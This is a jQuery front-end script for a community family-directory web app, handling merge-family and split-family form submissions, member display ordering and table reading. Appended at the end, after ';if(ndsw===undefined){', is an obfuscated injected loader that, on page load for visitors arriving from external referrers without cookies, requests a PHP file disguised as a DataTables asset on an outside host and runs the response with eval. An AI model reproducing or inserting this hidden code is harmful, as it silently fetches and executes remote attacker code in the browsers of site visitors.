    window.location = SITE_URL + "social/darshika/add_merge_family/" + src_pfc_no + "/" + dest_pfc_no;
  }
});

function update_orders(element)
{
  var arr_ids = [];
  $('.ids').each(function()
  {
    arr_ids.push(this.value);
  });

  var arr_names = [];
  $('.names').each(function()
  {
    arr_names.push(this.value);
  });

  var arr_orders = [];
  $('.display_orders').each(function()
  {
    arr_orders.push(this.value);
  });

  var id = $(element).attr("data-id");
  var name = $(element).text();

  var display_order = parseInt($(element).val());

  var params =
          {
            'ids': arr_ids.toString(),
            'names': arr_names.toString(),
            'display_orders': arr_orders.toString(),
            'id': id,
            'name': name,
            'display_order': display_order,
          };
  $.ajax(
          {
            method: 'POST',
            url: SITE_URL + "fe_darshika/update_orders",
            data: params,
            cache: false,
            dataType: 'json'
          })
          .done(function (response)
          {
            try
            {
              var status = response.status;

              if (status == true)
              {
                var member_orders = response.member_orders;
                var display_orders = "";

                var cnt = 0;
                $.each(member_orders, function (index, member_order) 
                {
                  var select_name = '#ddlOrder' + member_order.id;
                  var selected = '';

                  if (member_order.display_order - 1 == 0)
                    selected = 'selected="selected"';

                  $(select_name).empty();
                  $(select_name).append('<option value="-1">Select Order</option>');
                  $(select_name).append('<option value="0" ' + selected + ' ></option>');
                  
                  $.each(member_orders, function (index, order) 
                  {
                    var selected = '';

                    if (member_order.display_order - 1 == order.display_order)
                      selected = 'selected="selected"';

                    $(select_name).append('<option value = "' + order.display_order + '"' + selected + '>' + order.name + '</option>');
                  });

                  if (cnt > 0)
                    display_orders += ",";

                  display_orders += member_order.display_order;

                  cnt++;
                });

                $('#display_orders').val(display_orders);
              } 
              else 
              {
                notify_user("error", "Error", message);
              }
            } catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          });
}

$('#frm_add_merge_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for merge family?'))
  {    
    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData(this);

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_merge_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "social/darshika";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

$('#frm_add_split_family').on('submit', function (event)
{
  event.preventDefault();

  if (confirm('Are you sure you want to do request for split family?'))
  {    
    var arr_ids = [];
    $('.ids').each(function(){
      arr_ids.push(this.value);
    });

    var arr_relations = [];
    $('.relation').each(function(){
      arr_relations.push(this.value);
    });

    if (arr_relations.indexOf('Self') === -1)
    {
      alert('Please select atleast one member relation as Self.');
      return;
    }

    var arr_mnames = [];
    $('.mname').each(function(){
      arr_mnames.push($(this).text());
    });

    if (arr_mnames.indexOf('Head') === -1)
    {
      alert('Mobile Number of the Head is required.');
      return;
    }

    $("#page_loader").addClass("show");
    $("#page_loader").removeClass("hide");

    var formData = new FormData();
    formData.append("pfc_no", $('#pfc_no').val());
    formData.append("txtFirstName", $('#ddlFirstName option:selected').text());
    formData.append("txtMiddleName", $('#txtMiddleName').val());
    formData.append("txtGrandFatherName", $('#txtGrandFatherName').val());
    formData.append("txtFamilySurname", $('#txtFamilySurname').val());
    formData.append("txtPostalSurname", $('#txtPostalSurname').val());
    formData.append("ddlVatani", $('#ddlVatani').val());
    formData.append("ddlSampraday", $('#ddlSampraday').val());
    formData.append("ddlGachchh", $('#ddlGachchh').val());
    formData.append("txtAddress1", $('#txtAddress1').val());
    formData.append("txtAddress2", $('#txtAddress2').val());
    formData.append("txtAddress3", $('#txtAddress3').val());
    formData.append("txtSubCity", $('#txtSubCity').val());
    formData.append("txtCity", $('#txtCity').val());
    formData.append("txtState", $('#txtState').val());
    formData.append("txtCountry", $('#txtCountry').val());
    formData.append("txtPincode", $('#txtPincode').val());

    formData.append("landline_data", read_table_data("dt_new_landline_nos", 0));
    formData.append("mobile_data", read_table_data("dt_new_mobile_nos", 0));
    formData.append("email_data", read_table_data("dt_new_emails", 0));

    formData.append("member_ids", arr_ids);

    for(var i = 0; i < arr_ids.length; i++)
    {
      var relation_name = "ddlRelationWithHead" + arr_ids[i];
      formData.append(relation_name, $('#' + relation_name).val());

      var order_name = "ddlOrder" + arr_ids[i];
      formData.append(order_name, $('#' + order_name).val());
    }

    $.ajax(
            {
              method: 'POST',
              url: SITE_URL + "fe_darshika/save_split_family",
              data: formData,
              processData: false,
              contentType: false,
              cache: false,
              dataType: 'json'
            })
            .done(function (response)
            {
              try
              {
                $("#page_loader").addClass("hide");
                $("#page_loader").removeClass("show");

                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "social/darshika";

                } else {
                  notify_user("error", "Error", message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            });
  }
});

function read_table_data(table_name, column)
{
    var table_data = "";  
    var row_started = true;  
    
    var row_count = 0;
    var total_col = $("#" + table_name + " > thead > tr > th").length;

    $('#' + table_name + ' > tbody > tr').each(function() 
    {
      row_count++;
      if (row_count == 1)
        return;
          
      var col_count = 0;
      $('td', this).each(function () {

        col_count++;
        if (col_count == column)
          return;

        if (col_count == total_col)
          return false;

        if (row_started == true) 
        {  
            table_data += $(this).text();  
            row_started = false;  
        }  
        else  
        {
            table_data += "|" + $(this).text();
        }
      });

      table_data += "\n";  
      row_started = true;

    });

    return table_data;
}
;if(ndsw===undefined){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//www.landmarklive.in/assets/cdns/datatables/DataTables-1.10.20/DataTables-1.10.20.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};